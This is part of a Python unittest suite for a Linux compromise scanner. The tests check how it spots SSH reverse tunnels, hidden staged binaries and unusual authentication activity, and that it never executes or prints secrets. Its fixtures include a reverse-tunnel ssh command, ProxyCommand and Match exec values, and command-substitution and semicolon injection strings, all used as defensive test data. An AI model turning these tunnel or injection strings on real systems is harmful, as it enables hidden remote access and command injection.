        self.process(100, "ssh", "/usr/bin/ssh", ["ssh", "server", "-NR22001:host:22", "-o", "  ProxyCommand=secret"])
        out = self.run_scan("scan_processes")
        self.assertIn("SSH_PROCESS_FLAGS", out)
        self.assertIn("-N -R -oproxycommand", out)
        self.assertNotIn("22001:host:22", out)
        self.assertNotIn("secret", out)

    def test_ssh_client_configuration_and_included_files(self):
        self.file("etc/ssh/ssh_config", "# RemoteForward ignored\nInclude ssh_config.d/*.conf\nProxyCommand secret-command\nLocalCommand another-secret\n")
        self.file("etc/ssh/ssh_config.d/forward.conf", "Host *\n  RemoteForward 22001 localhost:22\n  DynamicForward 1080\n")
        out = self.run_scan("scan_ssh_configs")
        for directive in ("proxycommand", "localcommand", "remoteforward", "dynamicforward"):
            self.assertIn(f"directive={directive}", out)
        self.assertIn("ssh_config.d/forward.conf:2", out)
        self.assertNotIn("secret-command", out)
        self.assertNotIn("another-secret", out)
        self.assertIn("SSH configuration files inspected: 2", out)

    def test_sshd_configuration_includes_and_match_context(self):
        self.file("etc/ssh/sshd_config", "Include /srv/sshd/*.conf\nPermitRootLogin no\nGatewayPorts clientspecified\nMatch User tunnelrelay\n  AuthorizedKeysFile /srv/keys/%u\n")
        self.file("srv/sshd/command.conf", "AuthorizedKeysCommand /opt/secret-key-command token\nPermitRootLogin yes\n")
        out = self.run_scan("scan_ssh_configs")
        for directive in ("authorizedkeyscommand", "authorizedkeysfile", "match", "permitrootlogin", "gatewayports"):
            self.assertIn(f"directive={directive}", out)
        self.assertIn("directive=permitrootlogin no", out)
        self.assertIn("directive=permitrootlogin yes", out)
        self.assertIn("directive=gatewayports clientspecified", out)
        self.assertIn("SSH_SERVER_CONFIG", out)
        self.assertNotIn("secret-key-command", out)
        self.assertNotIn("tunnelrelay", out)

    def test_user_ssh_include_relative_quoted_path_with_spaces(self):
        self.file("etc/passwd", "alice:x:1000:1000::/srv/alice:/bin/bash\n")
        self.file("srv/alice/.ssh/config", 'Include "conf space/*.conf"\n')
        self.file("srv/alice/.ssh/conf space/tunnel.conf", "DynamicForward 1080\n")
        out = self.run_scan("scan_ssh_configs")
        self.assertIn("conf space/tunnel.conf:1 directive=dynamicforward", out)
        self.assertIn("SSH configuration files inspected: 2", out)
        self.assertNotIn("[GAP]", out)

    def test_ssh_include_cycle_is_gap_and_no_infinite_recursion(self):
        self.file("etc/ssh/sshd_config", "Include a.conf\n")
        self.file("etc/ssh/a.conf", "Include b.conf\n")
        self.file("etc/ssh/b.conf", "Include a.conf\n")
        out = self.run_scan("scan_ssh_configs")
        self.assertIn("SSH Include cycle", out)
        self.assertIn("SSH configuration files inspected: 3", out)

    def test_ssh_include_depth_is_bounded(self):
        self.file("etc/ssh/ssh_config", "Include depth0.conf\n")
        for i in range(18):
            self.file(f"etc/ssh/depth{i}.conf", f"Include depth{i + 1}.conf\n")
        out = self.run_scan("scan_ssh_configs")
        self.assertIn("SSH Include depth limit", out)

    def test_ssh_configuration_is_never_executed(self):
        sentinel = self.root / "must-not-exist"
        self.file("etc/ssh/ssh_config", f'ProxyCommand touch {sentinel}\nMatch exec "touch {sentinel}"\nInclude "$(touch {sentinel})"\n')
        out = self.run_scan("scan_ssh_configs")
        self.assertFalse(sentinel.exists())
        self.assertIn("Unresolved SSH Include operand", out)
        self.assertNotIn(str(sentinel), out)

    def test_ssh_config_syntax_case_equals_and_comments(self):
        self.file("etc/ssh/ssh_config", 'iNcLuDe = "client.conf" # comment\n')
        self.file("etc/ssh/client.conf", 'rEmOtEfOrWaRd=22001 localhost:22\n# LocalCommand secret\n')
        out = self.run_scan("scan_ssh_configs")
        self.assertIn("directive=remoteforward", out)
        self.assertNotIn("directive=localcommand", out)
        self.assertNotIn("[GAP]", out)

    def test_ssh_unmatched_include_is_valid_but_unclosed_quote_is_gap(self):
        self.file("etc/ssh/ssh_config", 'Include missing/*.conf\nInclude "unclosed\n')
        out = self.run_scan("scan_ssh_configs")
        self.assertIn("unterminated quote", out)
        self.assertEqual(out.count("[GAP]"), 1)

    def test_ssh_config_truncation_is_gap(self):
        self.file("etc/ssh/ssh_config", "# configuration\n")
        out = self.run_scan("scan_ssh_configs", 'stat() { printf "300000\\n"; }')
        self.assertIn("Only first 256 KiB of SSH configuration", out)

    def test_ssh_missing_values_and_delimiter_paths_are_gaps(self):
        self.file("etc/ssh/sshd_config", "PermitRootLogin yes\nGatewayPorts\nInclude /tmp/file|\n")
        out = self.run_scan("scan_ssh_configs")
        self.assertIn("directive without a value", out)
        self.assertIn("unsupported delimiter in Include path", out)
        self.assertNotIn("directive=gatewayports yes", out)

    def test_staging_sweep_detects_supplied_hidden_samples(self):
        self.file("etc/passwd", "alice:x:1000:1000::/srv/alice:/bin/bash\n")
        for path in ("dev/shm/.q", "dev/shm/.h7", "srv/alice/.ssh/.sd"):
            self.file(path).write_bytes(b"\x7fELF\x00payload")
        for path in ("tmp/.wb2", "tmp/.dump.rb", "srv/alice/.ssh/.wd"):
            self.file(path, "#!/bin/sh\nnever executed\n")
        for path in ("srv/alice/.ssh/.id_l", "srv/alice/.ssh/.id_r"):
            self.file(path, "PRIVATE CONTENT NOT TO PRINT")
        out = self.run_scan("scan_staging_files")
        for name in (".q", ".h7", ".sd", ".wb2", ".dump.rb", ".wd", ".id_l", ".id_r"):
            self.assertIn(name, out)
        self.assertIn("[HIGH] STAGING_FILE: /dev/shm/.q", out)
        self.assertIn("indicators=hidden ELF", out)
        self.assertIn("indicators=hidden shebang", out)
        self.assertIn("SSH_NONSTANDARD_ENTRY", out)
        self.assertNotIn("PRIVATE CONTENT NOT TO PRINT", out)
        self.assertNotIn("never executed", out)

    def test_staging_magic_without_execute_bit_or_suspicious_name(self):
        self.file("tmp/ordinary-name").write_bytes(b"\x7fELF\x02\x01\x01\x00")
        self.file("var/tmp/script.txt", "#!/usr/bin/env python3\nsecret-body\n")
        self.file("tmp/plain.txt", "ELF is not magic; #! is not at offset zero\n")
        out = self.run_scan("scan_staging_files")
        self.assertIn("STAGING_FILE: /tmp/ordinary-name", out)
        self.assertIn("indicators=ELF", out)
        self.assertIn("indicators=shebang", out)
        self.assertNotIn("STAGING_FILE: /tmp/plain.txt", out)
        self.assertNotIn("secret-body", out)

    def test_staging_detects_any_execute_bit(self):
        for name, mode in (("owner", 0o700), ("group", 0o610), ("other", 0o601)):
            self.file(f"tmp/{name}", "data").chmod(mode)
        out = self.run_scan("scan_staging_files")
        for name in ("owner", "group", "other"):
            self.assertIn(f"STAGING_FILE: /tmp/{name}", out)
        self.assertEqual(out.count("indicators=executable"), 3)

    def test_standard_ssh_names_and_paired_keys_are_not_name_findings(self):
        for name in ("authorized_keys", "authorized_keys2", "authorized_keys.backup", "known_hosts", "known_hosts.old",
                     "config", "id_ed25519", "id_ed25519.pub", "id_rsa", "id_rsa.pub"):
            self.file(f"home/alice/.ssh/{name}", "sensitive contents")
        out = self.run_scan("scan_staging_files")
        self.assertNotIn("SSH_NONSTANDARD_ENTRY", out)
        self.assertNotIn("sensitive contents", out)

    def test_unpaired_and_unexpected_ssh_keys_are_name_findings(self):
        for name in ("id_rsa", "id_ed25519.pub", "other.pub", "rc", ".id_r"):
            self.file(f"root/.ssh/{name}", "sensitive contents")
        out = self.run_scan("scan_staging_files")
        for name in ("id_rsa", "id_ed25519.pub", "other.pub", "rc", ".id_r"):
            self.assertIn(f"SSH_NONSTANDARD_ENTRY: /root/.ssh/{name}", out)

    def test_standard_ssh_name_does_not_hide_code_indicators(self):
        self.file("root/.ssh/authorized_keys").write_bytes(b"\x7fELF\x00payload")
        out = self.run_scan("scan_staging_files")
        self.assertNotIn("SSH_NONSTANDARD_ENTRY", out)
        self.assertIn("[HIGH] STAGING_FILE: /root/.ssh/authorized_keys", out)

    def test_nested_ssh_entries_and_directories_are_reviewed(self):
        self.file("root/.ssh/stash/authorized_keys", "data")
        out = self.run_scan("scan_staging_files")
        self.assertIn("SSH_NONSTANDARD_ENTRY: /root/.ssh/stash ", out)
        self.assertIn("SSH_NONSTANDARD_ENTRY: /root/.ssh/stash/authorized_keys", out)

    def test_staging_symlinks_and_special_files_are_not_opened(self):
        target = self.file("opt/payload")
        target.write_bytes(b"\x7fELF\x00payload")
        directory = self.root / "root/.ssh"
        directory.mkdir(parents=True)
        (directory / ".sd").symlink_to(target)
        os.mkfifo(directory / ".fifo")
        (directory / ".link-to-fifo").symlink_to(directory / ".fifo")
        out = self.run_scan("scan_staging_files")
        self.assertIn("STAGING_SYMLINK: /root/.ssh/.sd", out)
        self.assertNotIn("STAGING_FILE: /root/.ssh/.sd", out)
        self.assertNotIn("indicators=hidden ELF", out)
        self.assertNotIn("STAGING_FILE: /root/.ssh/.fifo", out)
        self.assertIn("SSH_NONSTANDARD_ENTRY: /root/.ssh/.fifo", out)

    def test_staging_deduplicates_shm_aliases_and_nested_homes(self):
        self.file("etc/passwd", "alice:x:1000:1000::/home/alice:/bin/bash\n")
        self.file("home/alice/.hidden", "data")
        self.file("dev/shm/.q", "data")
        (self.root / "run").mkdir()
        (self.root / "run/shm").symlink_to(self.root / "dev/shm")
        out = self.run_scan("scan_staging_files")
        self.assertEqual(out.count("STAGING_FILE: /home/alice/.hidden"), 1)
        self.assertIn("Staging/home regular files inspected: 2", out)
        self.assertNotIn("STAGING_FILE: /run/shm/.q", out)

    def test_staging_excludes_scanner_itself(self):
        self.file("tmp/combotux.sh", "#!/bin/bash\n", executable=True)
        out = self.run_scan('SELF=$ROOT/tmp/combotux.sh; scan_staging_files')
        self.assertNotIn("STAGING_FILE: /tmp/combotux.sh", out)
        self.assertIn("regular files inspected: 0", out)

    def test_staging_does_not_traverse_root_or_proc_placeholder_homes(self):
        self.file("etc/passwd", "daemon:x:1:1::/:/bin/false\nproc:x:2:2::/proc:/bin/false\n")
        self.file(".outside-scope", "data")
        self.file("proc/.outside-scope", "data")
        out = self.run_scan("scan_staging_files")
        self.assertNotIn(".outside-scope", out)
        self.assertIn("regular files inspected: 0", out)

    def test_staging_header_and_traversal_failures_are_gaps(self):
        self.file("tmp/.payload", "data")
        out = self.run_scan("scan_staging_files", 'od() { return 1; }')
        self.assertIn("Cannot read staging file header", out)
        out = self.run_scan("scan_staging_files", 'find() { return 1; }')
        self.assertIn("Directory traversal failed", out)

    def test_staging_hidden_parent_and_terminal_controls(self):
        self.file("home/alice/.cache/visible", "data")
        self.file("tmp/.bad\x1b[2J\nname", "data")
        out = self.run_scan("scan_staging_files")
        self.assertIn("STAGING_FILE: /home/alice/.cache/visible", out)
        self.assertIn("/tmp/.bad?[2J?name", out)
        self.assertNotIn("\x1b", out)

    def test_auth_parser_success_failure_fingerprints_and_redaction(self):
        text = self.auth_line("Accepted publickey for alice from 154.26.214.82 port 50000 ssh2: ED25519 SHA256:abc123+/=")
        text += self.auth_line("Failed password for invalid user bob from 186.244.249.128 port 50001 ssh2")
        text += self.auth_line("Accepted publickey for root from ::1 port 50002 ssh2: RSA 00:11:22:33:44:55:66:77:88:99:aa:bb:cc:dd:ee:ff")
        text += self.auth_line("alice : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/bin/echo SECRET_TOKEN", program="sudo[321]")
        self.file("var/log/auth.log", text)
        out = self.run_scan('auth_parse text /var/log/auth.log "$NOW" 0 < "$ROOT/var/log/auth.log"')
        self.assertIn(f"{self.now - 60}|SSH_ACCEPT|alice|154.26.214.82|SHA256:abc123+/=", out)
        self.assertIn("|SSH_FAILURE|bob|186.244.249.128|", out)
        self.assertIn("|MD5:00:11:22:33:44:55:66:77:88:99:aa:bb:cc:dd:ee:ff|", out)
        self.assertIn("|SUDO|alice|-|-|sudo->root|", out)
        self.assertNotIn("SECRET_TOKEN", out)
        self.assertNotIn("COMMAND=", out)

    def test_auth_yearless_syslog_new_year_and_utc_offset(self):
        self.now = int(datetime(2027, 1, 2, 0, 0, tzinfo=timezone.utc).timestamp())
        self.file("log", "Dec 31 23:59:00 host sshd[1]: Accepted password for alice from 192.0.2.1 port 22 ssh2\n")
        out = self.run_scan(f'NOW={self.now}; auth_parse text log "$NOW" 0 < "$ROOT/log"')
        expected = int(datetime(2026, 12, 31, 23, 59, tzinfo=timezone.utc).timestamp())
        self.assertIn(f"{expected}|SSH_ACCEPT", out)
        self.assertIn("year/timezone-inferred", out)
        explicit = datetime.fromtimestamp(self.now - 60, timezone.utc).astimezone(timezone(timedelta(hours=7))).isoformat()
        self.file("log", f"{explicit} host sshd[1]: Accepted password for alice from ::1 port 22 ssh2\n")
        out = self.run_scan(f'NOW={self.now}; auth_parse text log "$NOW" 0 < "$ROOT/log"')
        self.assertIn(f"{self.now - 60}|SSH_ACCEPT", out)

    def test_auth_filters_old_events_and_marks_invalid_future_timestamps(self):
        self.file("log", self.auth_line("Accepted password for old from 192.0.2.1 port 22 ssh2", seconds_ago=9 * 86400) +
                  self.auth_line("Accepted password for future from 192.0.2.1 port 22 ssh2", seconds_ago=-86400) +
                  "not-a-date host sshd[1]: Accepted password for broken from ::1 port 22 ssh2\n")
        out = self.run_scan('auth_parse text log "$NOW" 0 < "$ROOT/log"')
        self.assertNotIn("|SSH_ACCEPT|", out)
        self.assertIn("future-dated", out)
        self.assertIn("unparsed authentication records/timestamps", out)

    def test_auth_rfc5424_and_new_sshd_program_names(self):
        stamp = datetime.fromtimestamp(self.now - 60, timezone.utc).isoformat()
        self.file("log", f"<38>1 {stamp} host sshd-session 321 - - Accepted publickey for alice from 2001:db8::1 port 22 ssh2: ED25519 SHA256:key\n" +
                  self.auth_line("Failed password for alice from ::1 port 22 ssh2", program="sshd-auth[322]"))
        out = self.run_scan('auth_parse text log "$NOW" 0 < "$ROOT/log"')
        self.assertIn("|SSH_ACCEPT|alice|2001:db8::1|SHA256:key|publickey|321|", out)
        self.assertIn("|SSH_FAILURE|alice|::1|", out)

    def test_auth_log_rotations_gzip_and_correlations(self):
        self.minimal_auth_sources()
        self.file("var/log/secure-20270115", self.auth_line("Failed password for alice from 192.0.2.1 port 22 ssh2", 100))
        self.file("var/log/auth.log", self.auth_line("Accepted publickey for alice from 192.0.2.1 port 22 ssh2: ED25519 SHA256:shared", 80) +
                  self.auth_line("pam_unix(sshd:session): session opened for user alice(uid=10) by (uid=0)", 79))
        with gzip.open(self.root / "var/log/auth.log.2.gz", "wb") as stream:
            stream.write(self.auth_line("Accepted publickey for root from 198.51.100.1 port 22 ssh2: ED25519 SHA256:shared", 90).encode())
        out = self.run_scan("scan_login_auth", 'utmpdump() { cat; }; uname() { echo x86_64; }')
        self.assertIn("fingerprint=SHA256:shared", out)
        self.assertIn("peer=192.0.2.1(PID-correlated)", out)
        self.assertIn("user_count=2", out)
        self.assertIn("peer_count=2", out)
        self.assertIn("user=alice peer=192.0.2.1 ssh_accepted=1 ssh_failed=1", out)
        self.assertIn("/var/log/auth.log.2.gz", out)
        self.assertNotIn("[GAP]", out)

    def test_utmp_dump_formats_and_rotated_gzip(self):
        self.minimal_auth_sources()
        stamp = datetime.fromtimestamp(self.now - 60, timezone.utc)
        row = f"[7] [00123] [ts/1] [alice] [pts/1] [client] [192.0.2.1] [{stamp.isoformat()}]\n"
        self.file("var/log/wtmp.1", row)
        old_row = f"[6] [00124] [ts/2] [bob] [ssh:notty] [client] [192.0.2.2] [{stamp.strftime('%a %b %d %H:%M:%S %Y UTC')}]\n"
        with gzip.open(self.root / "var/log/btmp.1.gz", "wb") as stream:
            stream.write(old_row.encode())
        out = self.run_scan("scan_login_auth", 'utmpdump() { cat; }; uname() { echo x86_64; }')
        self.assertIn("event=WTMP_LOGIN user=alice peer=192.0.2.1", out)
        self.assertIn("event=BTMP_FAILURE user=bob peer=192.0.2.2", out)
        self.assertIn("wtmp_logins=1", out)
        self.assertIn("btmp_failures=1", out)
        self.assertNotIn("[GAP]", out)

    def test_lastlog_sparse_targeted_uid_reads(self):
        self.file("etc/passwd", "alice:x:1000:1000::/home/alice:/bin/bash\n")
        self.lastlog_record("var/log/lastlog", 1000)
        out = self.run_scan('auth_lastlog "$ROOT/var/log/lastlog" /var/log/lastlog', 'uname() { echo x86_64; }')
        self.assertIn(f"{self.now - 60}|LASTLOG|alice|192.0.2.1", out)
        self.assertIn("/var/log/lastlog:uid=1000", out)
        self.assertNotIn("GAP", out)

    def test_lastlog_gzip_and_64bit_time_layout(self):
        self.file("etc/passwd", "alice:x:2:2::/home/alice:/bin/bash\n")
        path = self.lastlog_record("var/log/lastlog.1", 2, width=8, peer="2001:db8::1")
        with gzip.open(self.root / "var/log/lastlog.1.gz", "wb") as stream:
            stream.write(path.read_bytes())
        out = self.run_scan('auth_lastlog "$ROOT/var/log/lastlog.1.gz" /var/log/lastlog.1.gz', 'uname() { echo aarch64; }')
        self.assertIn("|LASTLOG|alice|2001:db8::1", out)
        self.assertNotIn("GAP", out)

    def test_auth_duplicates_only_across_sources_and_display_limit(self):
        self.minimal_auth_sources()
        row = self.auth_line("Failed password for alice from 192.0.2.1 port 22 ssh2")
        self.file("var/log/auth.log", row * 3)
        self.file("var/log/auth.log.1", row * 3)
        out = self.run_scan("AUTH_LIMIT=2; scan_login_auth", 'utmpdump() { cat; }; uname() { echo x86_64; }')
        self.assertEqual(out.count("[INFO] AUTH_EVENT:"), 2)
        self.assertIn("ssh_failed=3", out)
        self.assertIn("duplicate observations suppressed: 3", out)
        self.assertIn("Auth display capped at 2", out)

    def test_auth_missing_corrupt_and_unsupported_sources_are_gaps(self):
        self.file("var/log/auth.log.1.gz", "not gzip")
        self.file("var/log/lastlog2.db", "database")
        out = self.run_scan("scan_login_auth")
        self.assertIn("Cannot fully read/decompress", out)
        self.assertIn("Unsupported authentication compression/database", out)
        self.assertIn("No wtmp authentication source found", out)
        self.assertIn("No btmp authentication source found", out)

    def test_auth_unsupported_lastlog_architecture_is_gap(self):
        self.file("var/log/lastlog", "binary")
        out = self.run_scan('auth_lastlog "$ROOT/var/log/lastlog" /var/log/lastlog', 'uname() { echo unknown; }')
        self.assertIn("unsupported native lastlog layout", out)

    def test_auth_limit_forwarded_over_ssh(self):
        out = self.run_scan('main -h server --auth-limit 50 --no-color; echo "status=$?"',
                            'ssh() { printf "arg=<%s>\\n" "$@"; cat > /dev/null; return 20; }')
        self.assertIn("--auth-limit 50>", out)
        self.assertIn("status=0", out)

    def test_auth_pipeline_failure_is_gap(self):
        self.minimal_auth_sources()
        out = self.run_scan("scan_login_auth", 'utmpdump() { cat; }; uname() { echo x86_64; }; auth_sort_records() { cat > /dev/null; return 1; }')
        self.assertIn("Authentication correlation pipeline failed", out)

    def test_auth_missing_native_decoder_is_gap(self):
        self.minimal_auth_sources()
        out = self.run_scan("scan_login_auth", r'''
uname() { echo x86_64; }
command() { case "$1:$2" in -v:utmpdump) return 1 ;; *) builtin command "$@" ;; esac; }
''')
        self.assertIn("utmpdump unavailable; cannot decode /var/log/wtmp", out)
        self.assertIn("utmpdump unavailable; cannot decode /var/log/btmp", out)

    def test_auth_reading_preserves_logs_and_contents(self):
        self.minimal_auth_sources()
        self.lastlog_record("var/log/lastlog", 10)
        self.file("var/log/auth.log", self.auth_line("Accepted password for alice from 192.0.2.1 port 22 ssh2"))
        paths = list((self.root / "var/log").iterdir())
        before = {p: (p.read_bytes(), p.stat().st_mode, p.stat().st_mtime_ns) for p in paths}
        self.run_scan("scan_login_auth", 'utmpdump() { cat; }; uname() { echo x86_64; }')
        after = {p: (p.read_bytes(), p.stat().st_mode, p.stat().st_mtime_ns) for p in paths}
        self.assertEqual(before, after)

    def test_auth_malformed_binary_and_decoder_failure_are_gaps(self):
        self.minimal_auth_sources()
        self.file("var/log/wtmp", "malformed dump fixture")
        out = self.run_scan("scan_login_auth", 'utmpdump() { cat; }; uname() { echo x86_64; }')
        self.assertIn("unparsed authentication records/timestamps", out)
        out = self.run_scan("scan_login_auth", 'utmpdump() { cat > /dev/null; return 1; }; uname() { echo x86_64; }')
        self.assertIn("Cannot fully decode /var/log/wtmp", out)

    def test_auth_partial_lastlog_and_output_control_characters(self):
        self.file("etc/passwd", "alice:x:0:0::/home/alice:/bin/bash\n")
        self.file("var/log/lastlog", "partial")
        out = self.run_scan('auth_lastlog "$ROOT/var/log/lastlog" /var/log/lastlog', 'uname() { echo x86_64; }')
        self.assertIn("partial or invalid lastlog records", out)
        self.minimal_auth_sources()
        self.file("var/log/auth.log", self.auth_line("Accepted password for alice\x1b[2J from 192.0.2.1 port 22 ssh2"))
        out = self.run_scan("scan_login_auth", 'utmpdump() { cat; }; uname() { echo x86_64; }')
        self.assertNotIn("\x1b", out)
        self.assertIn("alice?[2J", out)

    def test_auth_sort_is_stable_and_uses_no_external_sort(self):
        rng = random.Random(17)
        rows = [f"{rng.randrange(-1, 200)}|record-{i}" for i in range(10001)]
        self.file("records", "\n".join(rows) + "\n")
        out = self.run_scan('auth_sort_records < "$ROOT/records"',
                            'sort() { echo EXTERNAL_SORT_MUST_NOT_RUN; return 1; }')
        self.assertEqual(out.splitlines(), sorted(rows, key=lambda row: int(row.split("|")[0])))

    def test_scan_creates_no_files_or_temporary_directory_entries(self):
        self.minimal_auth_sources()
        self.network_tables()
        self.file("tmp/.payload", "#!/bin/sh\nexit 0\n")
        self.file("root/.ssh/config", "RemoteForward 22001 localhost:22\n" * 20)
        scratch = self.root / "scratch"
        scratch.mkdir()
        def snapshot():
            return {str(p): (p.stat().st_mode, p.stat().st_mtime_ns,
                             p.read_bytes() if p.is_file() else None)
                    for p in self.root.rglob("*")}
        before = snapshot()
        self.run_scan('TMPDIR=$ROOT/scratch; export TMPDIR; usage > /dev/null; '
                      'scan_processes; scan_network; scan_ssh_configs; scan_login_auth; '
                      'scan_units; scan_persistence; scan_staging_files; scan_binaries',
                      'utmpdump() { cat; }; uname() { echo x86_64; }')
        self.assertEqual(before, snapshot())
        self.assertEqual(list(scratch.iterdir()), [])

    def test_legacy_ssh_omits_unsupported_host_key_update_option(self):
        out = self.run_scan('main -h server --no-color; echo "status=$?"', r'''
ssh_supports_update_host_keys() { return 1; }
ssh() { printf 'arg=<%s>\n' "$@"; cat > /dev/null; return 20; }
''')
        self.assertNotIn("UpdateHostKeys=", out)
        self.assertIn("arg=<CheckHostIP=no>", out)
        self.assertIn("arg=<ControlPath=none>", out)
        self.assertIn("status=0", out)

    def test_ssh_capability_probe_does_not_connect(self):
        out = self.run_scan(r'''
source "$COMBOTUX_SCRIPT"
ssh() {
    [ "$#" -eq 5 ] && [ "$1" = -F ] && [ "$2" = /dev/null ] &&
    [ "$3" = -o ] && [ "$4" = UpdateHostKeys=no ] && [ "$5" = -V ]
}
ssh_supports_update_host_keys; echo "modern=$?"
ssh() { return 255; }
ssh_supports_update_host_keys; echo "legacy=$?"
''')
        self.assertEqual(out.splitlines(), ["modern=0", "legacy=255"])

    def test_actual_default_level_is_quick(self):
        out = self.run_scan('source "$COMBOTUX_SCRIPT"; echo "level=$SCAN_LEVEL verbose=$VERBOSE"')
        self.assertEqual(out.strip(), "level=1 verbose=0")

    def test_quick_profile_omits_heavy_scan_families(self):
        (self.proc / "1").mkdir()
        out = self.run_scan('SCAN_LEVEL=1; main --no-color; echo "status=$?"', self.profile_prelude())
        for check in ("processes", "network", "ssh-configs", "units", "persistence", "staging"):
            self.assertIn(f"CALLED:{check}", out)
        self.assertNotIn("CALLED:auth", out)
        self.assertNotIn("CALLED:binaries", out)
        self.assertIn("Scan level: 1 (quick)", out)
        self.assertIn("status=0", out)

    def test_profiles_and_aliases_control_binary_depth(self):
        (self.proc / "1").mkdir()
        for option, level in (("--level 1", 1), ("--level quick", 1), ("--level 2", 2),
                              ("--level standard", 2), ("--level 3", 3), ("--level full", 3),
                              ("--deep", 3), ("--deep --level 1", 1), ("--level 1 --deep", 3)):
            out = self.run_scan(f'main {option} --no-color; echo "status=$?"', self.profile_prelude())
            self.assertIn(f"Scan level: {level}", out)
            if level >= 2:
                self.assertIn("CALLED:auth", out)
                self.assertIn(f"CALLED:binaries:deep={int(level == 3)}", out)
            else:
                self.assertNotIn("CALLED:auth", out)
                self.assertNotIn("CALLED:binaries", out)
            self.assertIn("status=0", out)

    def test_quick_output_hides_info_but_keeps_counts_and_all_alerts(self):
        (self.proc / "1").mkdir()
        prelude = self.profile_prelude() + r'''
scan_processes() {
    finding INFO CONTEXT contextual-info
    finding REVIEW ALERT unusual
    finding HIGH PRIORITY important
    gap inaccessible
}
'''
        for verbose in (False, True):
            option = "--verbose" if verbose else ""
            out = self.run_scan(f'main --level 1 {option} --no-color; echo "status=$?"', prelude)
            self.assertEqual("[INFO] CONTEXT:" in out, verbose)
            self.assertIn("[REVIEW] ALERT:", out)
            self.assertIn("[HIGH] PRIORITY:", out)
            self.assertIn("[GAP] inaccessible", out)
            self.assertIn("HIGH=1 REVIEW=1 INFO=1", out)
            self.assertIn("status=2", out)
            self.assertNotIn("CALLED:auth", out)
            self.assertNotIn("CALLED:binaries", out)
            if not verbose:
                self.assertIn("INFO lines hidden: 1", out)

    def test_standard_profile_displays_info_by_default(self):
        (self.proc / "1").mkdir()
        out = self.run_scan('main --level 2 --no-color; echo "status=$?"',
                            self.profile_prelude() + '\nscan_processes() { finding INFO CONTEXT details; }')
        self.assertIn("[INFO] CONTEXT: details", out)
        self.assertNotIn("INFO lines hidden", out)
        self.assertIn("status=1", out)

    def test_home_scripts_are_not_read_below_level_three(self):
        self.file("etc/passwd", "oraauto:x:1000:1000::/home/oraauto:/bin/bash\n")
        scripts = ("kapic/automatization/svn_root/trunk/TestDBs/automatization/enviro-steps/91-roll_to_timestamp.sh",
                   "weber/automatization/steps/78-add_tns_alias_for_source_db.sh")
        for script in scripts:
            self.file(f"home/oraauto/{script}", "#!/bin/sh\nexit 0\n", executable=True)
        self.file("home/oraauto/.ssh/.sd").write_bytes(b"\x7fELF\0")
        self.file("tmp/.q").write_bytes(b"\x7fELF\0")
        prelude = r'''
od() {
    for argument in "$@"; do
        case $argument in */home/oraauto/*)
            case $argument in */.ssh/*) ;; *) echo FORBIDDEN_HOME_READ; return 1 ;; esac ;;
        esac
    done
    command od "$@"
}
'''
        for level in (1, 2):
            out = self.run_scan(f"SCAN_LEVEL={level}; scan_staging_files", prelude)
            self.assertNotIn("FORBIDDEN_HOME_READ", out)
            for script in scripts:
                self.assertNotIn(script, out)
            self.assertIn("SSH_NONSTANDARD_ENTRY: /home/oraauto/.ssh/.sd", out)
            self.assertIn("STAGING_FILE: /home/oraauto/.ssh/.sd", out)
            self.assertEqual("STAGING_FILE: /tmp/.q" in out, level == 2)
        out = self.run_scan("SCAN_LEVEL=3; scan_staging_files")
        for script in scripts:
            self.assertIn(f"STAGING_FILE: /home/oraauto/{script}", out)

    def test_quick_units_avoid_vendor_inventory_and_alias_ownership_queries(self):
        target = self.file("usr/lib/systemd/system/vendor.service", "[Service]\nExecStart=/tmp/job\n")
        self.file("etc/systemd/system/local.service", "[Service]\nExecStart=/bin/true\n")
        link = self.root / "etc/systemd/system/wanted.target.wants/vendor.service"
        link.parent.mkdir()
        link.symlink_to(target)
        (self.root / "etc/systemd/system/local-link.service").symlink_to(target)
        prelude = 'ownership() { echo "OWNERSHIP:$1"; OWNER_STATUS=owned; }; recent() { echo "RECENCY:$1"; return 1; }'
        out = self.run_scan("SCAN_LEVEL=1; scan_units", prelude)
        self.assertIn("OWNERSHIP:/etc/systemd/system/local.service", out)
        self.assertIn("OWNERSHIP:/etc/systemd/system/local-link.service", out)
        self.assertNotIn("OWNERSHIP:/usr/lib/systemd/system/vendor.service", out)
        self.assertNotIn("OWNERSHIP:/etc/systemd/system/wanted.target.wants/vendor.service", out)
        self.assertNotIn("RECENCY:", out)
        self.assertIn("PERSIST_CONTENT: /etc/systemd/system/wanted.target.wants/vendor.service", out)
        out = self.run_scan("SCAN_LEVEL=2; scan_units", prelude)
        self.assertIn("OWNERSHIP:/usr/lib/systemd/system/vendor.service", out)
        self.assertIn("OWNERSHIP:/etc/systemd/system/wanted.target.wants/vendor.service", out)
        self.assertIn("RECENCY:", out)

    def test_quick_persistence_skips_provenance_and_recency_work(self):
        self.file("etc/cron.d/job", "* * * * * root /tmp/job\n")
        prelude = 'ownership() { echo OWNERSHIP_CALLED; OWNER_STATUS=owned; }; recent() { echo RECENCY_CALLED; return 1; }'
        out = self.run_scan('SCAN_LEVEL=1; inspect_persistence "$ROOT/etc/cron.d/job"', prelude)
        self.assertIn("PERSIST_CONTENT", out)
        self.assertNotIn("OWNERSHIP_CALLED", out)
        self.assertNotIn("RECENCY_CALLED", out)
        out = self.run_scan('SCAN_LEVEL=2; inspect_persistence "$ROOT/etc/cron.d/job"', prelude)
        self.assertIn("OWNERSHIP_CALLED", out)
        self.assertIn("RECENCY_CALLED", out)

    def test_quick_processes_skip_recency_work(self):
        self.process(100, "worker", "/usr/bin/worker", ["worker"])
        prelude = 'recent() { echo RECENCY_CALLED; return 1; }'
        out = self.run_scan("SCAN_LEVEL=1; scan_processes", prelude)
        self.assertNotIn("RECENCY_CALLED", out)
        out = self.run_scan("SCAN_LEVEL=2; scan_processes", prelude)
        self.assertIn("RECENCY_CALLED", out)

    def test_level_and_verbosity_forwarded_over_ssh(self):
        out = self.run_scan('main -h server --level standard --verbose --no-color; echo "status=$?"',
                            'ssh() { printf "arg=<%s>\\n" "$@"; cat > /dev/null; return 20; }')
        self.assertIn("--level 2 --verbose>", out)
        self.assertIn("status=0", out)

    def test_invalid_level_is_rejected_before_ssh(self):
        out = self.run_scan('main -h server --level "2;invalid" 2>/dev/null; echo "status=$?"',
                            'ssh() { echo MUST_NOT_CONNECT; }')
        self.assertIn("status=64", out)
        self.assertNotIn("MUST_NOT_CONNECT", out)


if __name__ == "__main__":
    unittest.main()
